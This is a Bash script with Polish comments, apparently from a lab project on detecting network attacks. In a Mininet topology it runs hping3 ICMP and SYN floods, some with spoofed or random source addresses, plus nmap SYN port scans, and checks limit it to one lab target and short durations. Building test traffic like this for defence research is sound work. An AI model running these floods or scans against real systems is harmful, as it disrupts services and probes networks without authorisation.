#!/usr/bin/env bash
# Profil atakującego. Uruchamiać z xterma h1:
#
#     bash traffic/attack.sh <tryb> [cel] [czas_w_sekundach]
#     bash traffic/attack.sh demo          # pełna sekwencja pokazowa
#
# Każdy atak ma narzucony limit czasu, żeby demo dało się kontrolować.

set -u

MODE="${1:-help}"
TARGET="${2:-10.0.0.2}"
SECONDS_LIMIT="${3:-15}"
SPOOFED_IP="10.0.0.55"

log() { printf '\n[%s] %s\n' "$(date +%H:%M:%S)" "$*"; }

usage() {
    cat <<'TXT'
Tryby:

  icmp-flood    Zalew ICMP. Scenariusz I z pracy Manso i in.
  spoof         Zalew ICMP ze stałym sfałszowanym adresem źródłowym.
                Scenariusz II. Blokada po adresie MAC, bo hping3 -a
                podmienia tylko nagłówek warstwy 3.
  big-packet    Zalew ICMP powiększonymi pakietami. Scenariusz III.
  rand-spoof    Zalew SYN z losowym adresem źródłowym przy każdym
                pakiecie. Pokazuje granicę reguły dopasowującej po
                adresie IP - patrz sekcja "Zakres własny" w README.
  syn-flood     Zalew TCP SYN na port 80.
  portscan      Skanowanie SYN portów. Materiał dla algorytmu Port Bingo
                z pracy Birkinshaw i in.
  portscan-20   Skan ograniczony do 20 najpopularniejszych portów.
  demo          Wszystkie powyższe po kolei, z przerwami.

Użycie:

  bash traffic/attack.sh icmp-flood 10.0.0.2 20
  bash traffic/attack.sh demo
TXT
}

# Testy tylko wewnatrz dedykowanej topologii Mininet.
case "$MODE" in help|--help|-h) usage; exit 0 ;; esac
if [ "$TARGET" != "10.0.0.2" ] || ! ip -4 addr show dev h1-eth0 2>/dev/null | grep -q 'inet 10.0.0.1/24'; then
    echo "Uruchom w xterm hosta h1 i wskaz wylacznie 10.0.0.2."
    exit 2
fi
if ! [[ "$SECONDS_LIMIT" =~ ^[0-9]+$ ]] || [ "$SECONDS_LIMIT" -lt 1 ] || [ "$SECONDS_LIMIT" -gt 30 ]; then
    echo "Dozwolony czas pojedynczego testu: 1-30 sekund."
    exit 2
fi

missing=0
for tool in hping3 nmap timeout; do
    command -v "$tool" >/dev/null 2>&1 || { echo "BRAK: $tool"; missing=1; }
done
if [ "$missing" -ne 0 ]; then
    echo
    echo "Instalacja: sudo apt install -y hping3 nmap coreutils"
    exit 1
fi

if [ "$(id -u)" -ne 0 ]; then
    echo "Ten skrypt wymaga uprawnień roota (surowe gniazda)."
    echo "W xtermie hosta Mininetu jesteś rootem - uruchom go tam."
    exit 1
fi

# `timeout` zwraca 124 przy wygaszeniu ataku - to oczekiwane, nie błąd.
run_timed() {
    timeout "$SECONDS_LIMIT" "$@" >/dev/null 2>&1
    local rc=$?
    [ "$rc" -eq 124 ] && return 0
    return "$rc"
}

atk_icmp_flood() {
    log "Zalew ICMP -> ${TARGET} (${SECONDS_LIMIT}s)"
    run_timed hping3 --flood --icmp "$TARGET"
}

atk_spoof() {
    log "Zalew ICMP ze sfałszowanym IP ${SPOOFED_IP} -> ${TARGET} (${SECONDS_LIMIT}s)"
    run_timed hping3 --flood --icmp -a "$SPOOFED_IP" "$TARGET"
}

atk_big_packet() {
    log "Zalew ICMP, pakiety 1400 B -> ${TARGET} (${SECONDS_LIMIT}s)"
    run_timed hping3 --flood --icmp -d 1400 "$TARGET"
}

atk_rand_spoof() {
    log "Zalew SYN z losowym adresem źródłowym -> ${TARGET} (${SECONDS_LIMIT}s)"
    run_timed hping3 --flood -S --rand-source -p 80 "$TARGET"
}

atk_syn_flood() {
    log "Zalew TCP SYN na port 80 -> ${TARGET} (${SECONDS_LIMIT}s)"
    run_timed hping3 --flood -S -p 80 "$TARGET"
}

atk_portscan() {
    log "Skanowanie SYN portów ${TARGET}"
    nmap -sS -T4 "$TARGET"
}

atk_portscan_20() {
    log "Skanowanie 20 najpopularniejszych portów ${TARGET}"
    nmap -sS -T4 --top-ports 20 "$TARGET"
}

case "$MODE" in
    icmp-flood)   atk_icmp_flood ;;
    spoof)        atk_spoof ;;
    big-packet)   atk_big_packet ;;
    rand-spoof)   atk_rand_spoof ;;
    syn-flood)    atk_syn_flood ;;
    portscan)     atk_portscan ;;
    portscan-20)  atk_portscan_20 ;;
    demo)
        log "Sekwencja pokazowa. Cel: ${TARGET}. Ctrl-C przerywa."
        for step in atk_icmp_flood atk_spoof atk_big_packet \
                    atk_syn_flood atk_rand_spoof atk_portscan_20; do
            "$step"
            log "Przerwa 5 s..."
            sleep 5
        done
        log "Sekwencja zakończona."
        ;;
    help|--help|-h) usage ;;
    *)
        echo "Nieznany tryb: ${MODE}"
        echo
        usage
        exit 1
        ;;
esac
